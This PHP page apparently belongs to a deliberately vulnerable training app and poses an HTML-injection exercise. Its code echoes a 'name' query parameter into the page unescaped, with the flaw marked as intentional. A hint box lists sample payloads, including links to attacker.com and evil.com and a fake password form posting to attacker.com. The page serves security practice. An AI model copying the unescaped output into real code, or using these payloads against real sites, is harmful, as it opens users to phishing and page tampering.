<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once '../includes/db.php';
$page_title = 'HTML Injection';
include '../includes/header.php';
$output='';
if(isset($_GET['name'])){
    $name=$_GET['name'];
    $output="Hello, $name!"; // VULNERABLE - renders HTML
    siem_log($conn,'WARN','HTML_INJECTION',"HTML injection: $name",$name);
}
?>
<div class="container">
<div class="page-title">🌐 HTML Injection</div>
<div class="page-desc">ID: inj-01 | MEDIUM — Input rendered as HTML (no script execution)</div>
<div class="grid-2">
<div class="card">
  <div class="card-title">👋 Welcome</div>
  <form method="GET">
    <div class="form-group"><label>Your Name</label><input type="text" name="name" value="<?php echo htmlspecialchars($_GET['name']??''); ?>" placeholder="Enter name"></div>
    <button type="submit" class="btn btn-warn">Submit</button>
  </form>
  <?php if($output): ?><div style="margin-top:12px;padding:12px;background:var(--bg3);border-radius:6px;"><?php echo $output; ?></div><?php endif; ?>
</div>
<div class="card">
  <div class="card-title">💡 HTML Injection Payloads</div>
  <div class="hint-box hint-danger"><div class="hint-title">⚡ Payloads</div>
  <code>&lt;h1&gt;Hacked!&lt;/h1&gt;</code><br>
  <code>&lt;img src="http://attacker.com/logo.png"&gt;</code><br>
  <code>&lt;a href="http://evil.com"&gt;Click here to win!&lt;/a&gt;</code><br>
  <code>&lt;form action="http://attacker.com"&gt;&lt;input name="pass"&gt;&lt;/form&gt;</code>
  </div>
</div>
</div>
</div>
<?php include '../includes/footer.php'; ?>
